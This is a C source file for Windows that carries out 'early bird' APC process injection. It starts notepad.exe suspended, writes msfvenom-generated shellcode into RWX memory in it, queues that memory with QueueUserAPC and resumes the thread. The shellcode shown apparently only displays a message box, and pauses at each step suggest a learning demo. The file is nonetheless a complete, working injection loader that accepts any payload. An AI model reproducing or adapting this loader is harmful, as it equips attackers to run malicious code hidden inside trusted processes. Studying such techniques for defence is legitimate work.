#include <Windows.h>
#include <stdio.h>
#include <tlhelp32.h>


// implement early bird injection using APC injection technique on a newly created process in suspended mode.
#define okay(msg, ...) printf("[+] " msg "\n", ##__VA_ARGS__)
#define info(msg, ...) printf("[i] " msg "\n", ##__VA_ARGS__)
#define error(msg, ...) printf("[!] " msg "\n", ##__VA_ARGS__)

//  msfvenom -p windows/x64/messagebox TEXT="hireme" TITLE="i love malware" -f c -v shellcode
unsigned char shellcode[] =
"\xda\xc3\xbf\x62\x49\x89\xe8\xd9\x74\x24\xf4\x58\x33\xc9"
"\xb1\x74\x83\xc0\x04\x31\x78\x13\x03\x1a\x5a\x6b\x1d\x26"
"\x14\xe8\x3a\x26\x4d\x2e\xc2\xc6\x8e\xee\x92\x87\xde\xa2"
"\x45\x51\x97\x73\xb4\x38\x6f\xff\x6a\xa2\x27\x74\xd8\x3a"
"\xf0\x01\x8f\x1a\x48\x9d\x42\x0a\x00\xae\x15\xe0\xda\xfd"
"\x68\x3d\x92\xcc\x4a\x11\x1f\x4e\x37\x6b\x4c\xb0\x86\xaa"
"\x45\xbd\x49\x2d\x97\x5c\xa4\x7f\x56\xf0\x7f\xf4\x0a\xd2"
"\xf4\x48\x97\x5a\x0a\x9c\x6c\xda\x84\x1c\x73\xdb\xdc\x99"
"\xb3\xaf\xbb\xe9\x32\x80\x14\x62\x7c\x38\xd1\xff\x3d\x18"
"\x90\xfe\x6d\xbb\x74\x48\x71\xf5\x38\xc3\xb9\x8e\xf3\xd2"
"\x17\xc3\x32\x1d\xdf\xed\xf4\x31\xa1\xcc\x3c\x44\x63\xce"
"\x7f\x6e\x83\xa5\x8e\xc2\x40\x0a\x55\xd2\x03\xab\x44\x97"
"\x53\x93\x22\xdc\x24\x00\xe2\xe3\x74\x2e\xb5\x68\x78\xe7"
"\x71\xe5\xc1\xeb\x30\xf8\x11\x52\x48\xfe\x19\x1d\x4f\x2e"
"\x58\xc6\x0e\x96\x05\xaf\xca\x67\xe2\x0e\xb2\x26\x48\xd9"
"\xc7\x44\x4c\x98\x95\x6b\x6d\x42\x5b\xca\x34\x3b\xd0\xfe"
"\x21\xec\x19\x01\x4e\x4e\xaf\x43\xc6\x02\x1d\xe4\x1a\xd7"
"\x61\x1a\x1c\x41\x2b\x93\x78\x25\x2a\x4f\x24\xb7\x2c\x8f"
"\x6c\x31\xc9\xc6\xd2\x43\x12\xd9\x91\x4e\x18\xc7\xa6\x0f"
"\x48\xbe\xa1\x74\x3c\xc9\x43\x35\x07\x85\xd4\x90\x70\xea"
"\xce\x91\xf7\xfe\x99\x28\x09\xfe\x59\x72\x48\x44\x70\x04"
"\x21\xb8\x7c\xd1\xe6\xe8\xcf\xeb\xcf\x45\xe1\xcb\x98\xaa"
"\xc1\x84\x91\x96\x8a\xeb\x62\x5e\x82\xd5\x22\xe4\x7e\xda"
"\x7b\xf8\x80\x30\xcb\x71\xb9\xd1\xdc\xc0\x1e\x6a\x54\x20"
"\xd6\xfb\x9f\xe5\x5d\x62\xfa\x91\xc0\x6a\xd0\x11\x82\x51"
"\x9b\xa3\x84\x59\x55\x1b\xe7\x34\x01\x5b\xe8\xc6\xc9\x5b"
"\xa9\x96\x88\x0b\x61\x9e\xe9\xfc\x26\xf7\xa0\x33\x09\x9d"
"\x37\x6a\xc8\x32\xaa\x70\xac\x75\x6e\xac\x65\x7b\x6e\xe4"
"\x08\x3f\x54\xec\xd4\xc0\xfc\x44\x50\x26\xaa\x04\x23\xf7"
"\x12\xf4\xe2\xa7\xdd\x0b\x24\x06\x8e\xba\x5a\x41\x63\xb5"
"\x64\x1e\xf5\x04\x27\x25\x7c\x4a\x97\xdf\x80\x87\xa0\xee"
"\xac\x6f\xce\xdb\xda\x61\x71\x66\xd4\xfa\x6c\xf6\x1a\xd1"
"\x34\x06\x51\x7b\x1c\xa6\x20\xdd\x34\x95\xc8\xde\xe2\xae"
"\x71\xe4\x25\x13\x70\x98\x3f\xeb\x87\x80\x35\xee\xcc\x07"
"\xa5\x82\x5d\xed\xc9\x3b\xe3\x78\x13\x44\x36";

BOOL CreateRemoteProcessDebug(IN LPWSTR szProcessName, OUT HANDLE* hProcess, OUT HANDLE* hThread) {
	STARTUPINFO si = { 0 };
	si.cb = sizeof(STARTUPINFO);
	PROCESS_INFORMATION pi = { 0 };
	if (!CreateProcess(szProcessName, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
		error("CreateProcess Failed With Error : %d", GetLastError());
		return FALSE;
	}
	okay("Created a new process \"%ls\" in debug mode with PID: %d, PRESS ENTER", szProcessName, pi.dwProcessId);
	getchar();
	*hProcess = pi.hProcess;
	*hThread = pi.hThread;
	return TRUE;
}

BOOL GetRemoteThreadHandle(IN HANDLE hProcess, OUT HANDLE* hThread) {
	HANDLE hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, NULL);
	if (hSnapShot == INVALID_HANDLE_VALUE) {
		error("CreateToolhelp32Snapshot Failed With Error : %d", GetLastError());
		return FALSE;
	}

	THREADENTRY32 Thrd = { .dwSize = sizeof(THREADENTRY32) };
	while (Thread32Next(hSnapShot, &Thrd)) {
		if (Thrd.th32OwnerProcessID == GetProcessId(hProcess)) {
			okay("Thread found with TID: %d within the targeted process, PRESS ENTER", Thrd.th32ThreadID);
			getchar();
			*hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, Thrd.th32ThreadID);
			if (*hThread == NULL) {
				error("OpenThread Failed With Error : %d", GetLastError());
				CloseHandle(hSnapShot);
				return FALSE;
			}
			CloseHandle(hSnapShot);
			return TRUE;
		}
	}
	CloseHandle(hSnapShot);
	info("No thread found for process. bad luck");
	return FALSE;
}

BOOL QueueEarlyBirdAPCInjection(IN HANDLE hProcess, IN HANDLE hThread, IN LPVOID lpPayload, IN SIZE_T dwSize) {
	LPVOID lpRemoteMem = VirtualAllocEx(hProcess, NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE); // RWX i know i know
	if (lpRemoteMem == NULL) {
		error("VirtualAllocEx Failed With Error : %d", GetLastError());
		return FALSE;
	}
	info("Allocated Memory in Remote Process at Address: %p, PRESS ENTER", lpRemoteMem);
	getchar();

	if (!WriteProcessMemory(hProcess, lpRemoteMem, lpPayload, dwSize, NULL)) {
		error("WriteProcessMemory Failed With Error : %d", GetLastError());
		VirtualFreeEx(hProcess, lpRemoteMem, 0, MEM_RELEASE);
		return FALSE;
	}
	info("Payload Written Successfully to Remote Process Memory at Address: %p, PRESS ENTER", lpRemoteMem);
	getchar();

	if (!QueueUserAPC((PAPCFUNC)lpRemoteMem, hThread, 0)) {
		error("QueueUserAPC Failed With Error : %d", GetLastError());
		VirtualFreeEx(hProcess, lpRemoteMem, 0, MEM_RELEASE);
		return FALSE;
	}



	okay("Payload Queued Successfully, PRESS ENTER");
	getchar();

	return TRUE;
}

int main(int argc, char** argv) {

	HANDLE hProcess = NULL;
	HANDLE hThread = NULL;

	CreateRemoteProcessDebug(L"C:\\Windows\\System32\\notepad.exe", &hProcess, &hThread);
	info("Process created in debug mode. PID: %d.  PRESS ENTER", GetProcessId(hProcess));
	getchar();

	GetRemoteThreadHandle(hProcess, &hThread);

	QueueEarlyBirdAPCInjection(hProcess, hThread, shellcode, sizeof(shellcode));

	info("APC Injection Queued. Resuming the thread to trigger the payload. PRESS ENTER");
	getchar();



	ResumeThread(hThread);
	info("Thread Resumed. Waiting for the thread to finish execution.");
	WaitForSingleObject(hThread, INFINITE);


	okay("Done! Press <Enter> to quit.");
	getchar();
	return 0;
}
